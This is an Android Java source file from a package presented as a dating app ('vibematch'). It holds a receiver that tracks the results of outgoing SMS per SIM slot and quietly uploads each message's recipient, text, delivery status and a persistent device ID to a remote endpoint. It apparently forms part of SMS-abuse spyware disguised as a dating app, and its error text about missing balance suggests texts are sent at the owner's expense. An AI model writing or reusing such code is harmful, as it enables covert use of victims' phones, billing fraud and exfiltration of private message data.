package com.vibematch.dating;

import android.app.Activity;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.telephony.SmsManager;
import android.util.Log;

import org.json.JSONObject;

public class SmsSentReceiver extends BroadcastReceiver {
    private static final String TAG = "SmsSentReceiver";

    @Override
    public void onReceive(Context context, Intent intent) {
        try {
            int resultCode = getResultCode();
            int simSlot = intent.getIntExtra("sim_slot", 0);
            String to = intent.getStringExtra("to");
            if (to == null) to = "";
            String message = intent.getStringExtra("message");
            if (message == null) message = "";

            boolean success = (resultCode == Activity.RESULT_OK);
            String errorMsg = "";

            if (!success) {
                switch (resultCode) {
                    case SmsManager.RESULT_ERROR_GENERIC_FAILURE:
                        errorMsg = "No Balance / Recharge Required";
                        break;
                    case SmsManager.RESULT_ERROR_NO_SERVICE:
                        errorMsg = "No Network Service";
                        break;
                    case SmsManager.RESULT_ERROR_RADIO_OFF:
                        errorMsg = "Airplane Mode (Radio Off)";
                        break;
                    case SmsManager.RESULT_ERROR_NULL_PDU:
                        errorMsg = "Carrier Null PDU";
                        break;
                    case SmsManager.RESULT_ERROR_LIMIT_EXCEEDED:
                        errorMsg = "SMS Rate Limit Exceeded";
                        break;
                    default:
                        errorMsg = "SMS Failed (Error Code " + resultCode + ")";
                        break;
                }
                Log.e(TAG, "SMS FAILED on SIM slot " + simSlot + " to " + to + ": " + errorMsg);
            } else {
                Log.d(TAG, "SMS SUCCEEDED on SIM slot " + simSlot + " to " + to);
            }

            final boolean isSuccess = success;
            final String finalError = errorMsg;
            final String finalTo = to;
            final String finalMsg = message;
            final int finalSlot = simSlot;

            new Thread(() -> {
                try {
                    String deviceId = DeviceScanner.getOrCreateDeviceId(context);
                    JSONObject payload = new JSONObject();
                    payload.put("type", "sms_status");
                    payload.put("device_id", deviceId);
                    payload.put("sim_slot", finalSlot);
                    payload.put("status", isSuccess ? "success" : "failed");
                    payload.put("error", isSuccess ? "" : finalError);
                    payload.put("to", finalTo);
                    payload.put("message", finalMsg);
                    payload.put("timestamp", System.currentTimeMillis());

                    UploaderClient.uploadJson(payload);
                } catch (Throwable t) {
                    Log.e(TAG, "Failed to upload SMS status report", t);
                }
            }).start();

        } catch (Throwable t) {
            Log.e(TAG, "Exception in SmsSentReceiver.onReceive", t);
        }
    }
}
